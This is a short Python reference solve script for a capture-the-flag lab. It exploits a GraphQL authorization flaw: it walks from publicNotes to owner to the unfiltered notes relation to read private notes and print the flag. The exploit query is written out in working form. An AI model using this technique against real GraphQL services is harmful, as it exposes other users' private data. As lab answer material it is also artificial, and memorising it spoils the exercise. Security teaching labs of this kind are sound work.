#!/usr/bin/env python3
"""Reference exploit for lab 12 (Graph).

Usage: python solve.py http://127.0.0.1:<port>

publicNotes only returns public notes, but each note's `owner` is a full UserType whose
`notes` relation is not filtered, so we walk publicNotes -> owner -> notes.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import json
import re
import sys
import urllib.parse
import urllib.request

QUERY = "{ publicNotes { owner { notes { title body isPrivate } } } }"


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    # GET queries need no CSRF token.
    url = f"{base}/graphql?" + urllib.parse.urlencode({"query": QUERY})
    request = urllib.request.Request(url, headers={"Accept": "application/json"})
    body = urllib.request.urlopen(request, timeout=10).read().decode()

    match = re.search(r"FLAG\{[0-9a-f]+\}", body)
    if not match:
        sys.exit(f"no flag in response: {body[:300]}")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
